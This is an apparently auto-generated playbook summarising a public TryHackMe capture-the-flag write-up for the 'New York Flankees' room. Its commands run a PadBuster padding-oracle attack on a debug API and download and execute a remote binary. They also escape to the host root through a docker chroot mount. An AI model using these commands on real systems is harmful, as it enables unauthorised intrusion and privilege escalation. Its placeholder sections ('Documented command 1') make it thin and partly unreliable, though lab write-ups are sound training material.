# New York Flankees

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-72D9932BB98021D0`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/thenewyorkflankees.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/thenewyorkflankees.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Public tryhackme write-up for New York Flankees.

## Concept

Public tryhackme write-up for New York Flankees.

## Objective

Reproduce the documented solution for New York Flankees and recover the flag.

## Prerequisites

- Install: sudo apt install libcrypt-ssleay-perl -y

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

wget, netcat, python, file, git, docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
sudo apt install libcrypt-ssleay-perl -y
git clone https://github.com/AonCyberLabs/PadBuster
chmod +x ./PadBuster/padBuster.pl
./PadBuster/padBuster.pl http://{target_ip}:8080/api/debug/39353661353931393932373334633638EA0DCC6E567F96414433DDF5DC29CDD5E418961C0504891F0DED96BA57BE8FCFF2642D7637186446142B2C95BCDEDCCB6D8D29BE4427F26D6C1B48471F810EF4 39353661353931393932373334633638EA0DCC6E567F96414433DDF5DC29CDD5E418961C0504891F0DED96BA57BE8FCFF2642D7637186446142B2C95BCDEDCCB6D8D29BE4427F26D6C1B48471F810EF4 16 -encoding 2

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
wget {target_ip}:1234/connect -O /tmp/connect
chmod +x /tmp/connect
/tmp/connect
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
/usr/bin/python3.9 -c 'import pty; pty.spawn("/bin/bash")'
docker run -it -v /:/host/ openjdk:11 chroot /host/ bash
```

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/thenewyorkflankees.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/thenewyorkflankees.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
